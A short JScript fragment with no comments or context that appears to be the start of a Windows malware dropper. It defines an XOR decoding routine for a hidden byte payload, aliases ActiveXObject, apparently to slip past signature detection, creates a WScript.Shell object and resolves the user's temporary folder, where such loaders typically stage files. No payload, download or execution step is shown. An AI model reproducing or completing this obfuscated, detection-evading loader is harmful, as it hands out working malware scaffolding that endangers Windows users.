function unpack(bytes,key){var out="";for(var i=0;i<bytes.length;i++){out+=String.fromCharCode(bytes[i]^key.charCodeAt(i%key.length));}return out;}
var factory=ActiveXObject;var sh=new factory("WScript.Shell");sh.ExpandEnvironmentStrings("%TEMP%");
